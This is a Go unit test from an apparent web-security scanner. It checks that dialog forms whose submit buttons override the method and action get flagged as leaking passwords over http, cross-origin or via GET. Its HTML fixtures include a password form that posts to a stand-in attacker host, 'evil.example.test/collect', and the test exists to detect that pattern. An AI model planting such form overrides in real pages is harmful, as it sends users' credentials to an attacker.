package formtransport

import (
	"testing"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

// Hardening 2026-12-29: a method="dialog" form was
// skipped whole, including its submit controls. A button
// inside it carrying formmethod="post" (or "get") and a
// formaction override submits for real — the override
// method replaces dialog — so a sensitive dialog form
// could post the password cross-origin over http with
// no verdict at all.
func TestHardening20261229DialogFormSubmitOverride(t *testing.T) {
	entries := Analyze([]models.Exchange{
		page("https://app.example.test/login",
			`<form method="dialog"><input type="password">`+
				`<button formmethod="post" `+
				`formaction="http://evil.example.test/collect">go</button></form>`),
	})
	if e, ok := verdicts(entries)[VerdictSensitiveOverHTTP]; !ok || !e.Loud {
		t.Errorf("entries = %+v, want loud sensitive-over-http", entries)
	}
	if e, ok := verdicts(entries)[VerdictCrossOriginSensitive]; !ok ||
		!e.Loud {
		t.Errorf("entries = %+v, want loud cross-origin-sensitive", entries)
	}
	// A formmethod="get" override on a dialog form puts
	// the secret in the URL the same way.
	entries = Analyze([]models.Exchange{
		page("https://app.example.test/login",
			`<form method="dialog"><input type="password">`+
				`<input type="submit" formmethod="get" formaction="/login"></form>`),
	})
	if e, ok := verdicts(entries)[VerdictSensitiveViaGET]; !ok || !e.Loud {
		t.Errorf("get-override entries = %+v, want loud sensitive-via-get",
			entries)
	}
	// Positive controls: a plain dialog form still does
	// not submit, a dialog override on a dialog form
	// still does not submit, a non-submit button's
	// override is inert, and an ordinary same-origin
	// https POST password form stays the quiet good shape.
	for _, body := range []string{
		`<form method="dialog"><input type="password"></form>`,
		`<form method="dialog"><input type="password">` +
			`<button formmethod="dialog" ` +
			`formaction="http://evil.example.test/x">go</button></form>`,
		`<form method="dialog"><input type="password">` +
			`<button type="button" formmethod="post" ` +
			`formaction="http://evil.example.test/x">go</button></form>`,
	} {
		if entries := Analyze([]models.Exchange{
			page("https://app.example.test/login", body),
		}); len(entries) != 0 {
			t.Errorf("control body %q entries = %+v, want none", body, entries)
		}
	}
	entries = Analyze([]models.Exchange{
		page("https://app.example.test/login",
			`<form method="post" action="/login">`+
				`<input type="password"></form>`),
	})
	if _, ok := verdicts(entries)[VerdictHTTPSPost]; !ok {
		t.Fatalf("https-post control entries = %+v", entries)
	}
}
